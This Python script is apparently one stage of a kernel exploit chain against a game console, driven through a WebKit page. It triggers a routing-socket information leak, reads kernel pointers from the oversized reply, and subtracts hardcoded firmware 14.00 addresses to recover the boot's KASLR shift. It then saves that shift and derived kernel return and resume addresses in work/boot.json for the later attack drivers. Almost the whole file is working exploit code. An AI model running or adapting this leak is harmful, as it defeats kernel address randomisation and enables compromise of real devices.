# -*- coding: utf-8 -*-
# slide.py — 2026-12-19 11:03: THIS BOOT'S KERNEL SHIFT. The console was restarted after the crash of 10:58, and every boot
#   moves the kernel by a different amount. The prior art's leak (mja00's gist: a routing request answers with more than it
#   should) is done once: the guard address in the answer minus its 14.00 value is the shift. It is written to work/boot.json
#   and every driver takes its boot constants from there (fd4.SLIDE, fd4.S_EXPECTED, fd4.RESUME).
#   Checked both ways on the boot before: the leak gave 0x19010000 and the return address into mi_switch on three parked
#   stacks gave the same (fd4.S_EXPECTED at +0x34b8 of a stack page).
#   Numbers read from the project's table (sysent-names-13.60.csv): socket 97, sendto 133, recvfrom 29, nanosleep 240.
import json, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
import kwalk

say = print
SOCKET, SENDTO, RECVFROM, NANOSLEEP = 97, 133, 29, 240
# the third party's unslid 14.00 values (payload.probe730.js line 150, read 2026-12-19 11:03; untrusted data, used as constants):
# the answer carries four kernel pointers, at +0x128, +0x150, +0x188 and +0x198; each minus its 14.00 value is the shift.
# (The boot before: 0x9cb6c310 − 0x83b5c310 = 0x19010000. My first formula used 0x83b5fa20, a neighbouring address, and
# was wrong — the check below caught it before anything was built on it.)
SIG_14_00 = {0x128: 0xffffffff809e3db7, 0x150: 0xffffffff8277d910, 0x188: 0xffffffff83b5c310, 0x198: 0xffffffff80d08650}
OFFS = tuple(sorted(SIG_14_00))
HDR = 0x98
DMAP = 0xffffc74000000000                 # what the kernel heap addresses began with in the boot before (a check, nothing more)
STAMP = time.strftime('%Y%m%d-%H%M%S')
OFFS = tuple(sorted(SIG_14_00))


def sa(family, length, payload=b'', fill=0):
    b = bytearray(length)
    b[0] = length & 0xff
    b[1] = family & 0xff
    b[2:2 + len(payload)] = payload
    for k in range(2 + len(payload), length):
        b[k] = fill
    return bytes(b)


def rtm(seq):
    body = sa(2, 16, struct.pack('>H4s', 0, bytes([127, 0, 0, 1]))) + sa(0, 0x40) + bytes([0xff, 28]) + b'\xee' * 0xfe
    h = bytearray(HDR)
    struct.pack_into('<HBBHi', h, 0, HDR + len(body), 5, 4, 0, 0x5)
    struct.pack_into('<H', h, 0xc, 0x49)
    struct.pack_into('<i', h, 0x10, seq)
    return bytes(h) + body


def qw(data, off):
    return struct.unpack_from('<Q', data, off)[0]


def call(specs, label, writes=None, timeout=40.0):
    o = dict(c=[[s, a] for s, a, x in specs], e=[k for k, (s, a, x) in enumerate(specs) if x])
    if writes:
        o['wa'] = writes
    v = kwalk.real_send(o, label, timeout)
    r = [int(x) for x in v['r']]
    err = dict(zip(v['ei'], v['e']))
    return [x if x != -1 or k not in err else ('E', err[k]) for k, x in enumerate(r)], v


def read(addr, n):
    data = b''
    while len(data) < n:
        k = min(2048, n - len(data))
        spec = '0x%x' % (addr + len(data))
        hx = kwalk.real_send(dict(c=[], pa=[[spec, k]]), 'read 0x%x' % (addr + len(data)), 40.0)['pa'].get(spec)
        assert hx, 'nothing at %s: the read would never end' % spec
        data += bytes.fromhex(hx)
    return data


say('slide.py %s' % time.strftime('%H:%M:%S'))
ping = kwalk.real_send('zkOPing', 'the page', 20.0)
say('page %s, run %s; the WebKit module %s; %s polls' % (ping.get('tag'), ping.get('run'), ping.get('module'), ping.get('polls')))
if ping.get('run') in ('44:299', '44:300', '44:301', '44:302', '44:303'):
    raise SystemExit('this is still the boot that crashed: the shift 0x19010000 stands')

A = int(kwalk.real_send(dict(c=[], mm=[0x20000]), 'the room of the leak', 40.0)['ma'], 16)
MSG, REP, ONE, TS = A + 0x8000, A + 0x10000, A + 0x5000, A + 0x5100
r, _ = call([(SOCKET, [17, 3, 0, 0, 0, 0], 'e')], 'routing socket', writes=[['0x%x' % ONE, '01000000'], ['0x%x' % TS, struct.pack('<qq', 0, 3000000).hex()]])
rfd = r[0]
assert isinstance(rfd, int) and rfd >= 0, 'the routing socket was refused: %s' % r
m = rtm(400)
r, _ = call([(SENDTO, [rfd, '0x%x' % MSG, len(m), 0, 0, 0], 'e'), (NANOSLEEP, [TS, 0, 0, 0, 0, 0], None), (RECVFROM, [rfd, '0x%x' % REP, 0x800, 0x80, 0, 0], 'e')], 'the leak', writes=[['0x%x' % MSG, m.hex()]])
say('routing socket fd %d; sendto %s; recvfrom %s' % (rfd, r[0], r[2]))
assert isinstance(r[2], int) and r[2] >= 0x1e0, 'the answer is short (%s): no shift in it' % r[2]
rep = read(REP, r[2])
open('/tmp/v19/work/console/slide-%s-leak.bin' % STAMP, 'wb').write(rep)
vals = [qw(rep, o) for o in OFFS]
slides = [v - SIG_14_00[o] for o, v in zip(OFFS, vals)]
slide = slides[2]
so = qw(rep, 0x178)
say('the four pointers: %s; struct socket %#x' % (' '.join('%#x' % x for x in vals), so))
say('each pointer minus its 14.00 value: %s' % ' '.join('+%#x: %#x' % (o, x) for o, x in zip(OFFS, slides)))
say('the shift of this boot: %#x' % slide)
assert all(x == slide for x in slides), 'the four pointers do not name one shift: %s' % ['%#x' % x for x in slides]
assert 0 < slide < 0x80000000 and slide & 0xffff == 0, 'not a shift a kernel base would have: %#x' % slide      # 0x19010000, then 0x5d610000
assert len(set(x >> 32 for x in vals)) == 1 and (vals[0] >> 32) == 0xffffffff, 'the four do not point into one kernel: %s' % ['%#x' % x for x in vals]
boot = dict(slide=slide, stamp=STAMP, guard=vals[2], pointers=['%#x' % x for x in vals], sock='%#x' % so, run=ping.get('run'))
txt = json.dumps(boot, indent=1)
open('/tmp/v19/work/boot.json', 'w', encoding='utf8').write(txt)
assert open('/tmp/v19/work/boot.json', encoding='utf8').read() == txt
say('WRITTEN work/boot.json: shift %#x; mi_switch return %#x; the resume address of a parked stack %#x' % (
    slide, 0xffffffff80e2e414 + slide, 0xffffffff808c0f04 + slide))
p = kwalk.real_send('zkOPing', 'the page', 20.0)
say('after the leak the page is alive (%s, run %s, %s polls, %s failed)' % (p.get('tag'), p.get('run'), p.get('polls'), p.get('failed')))
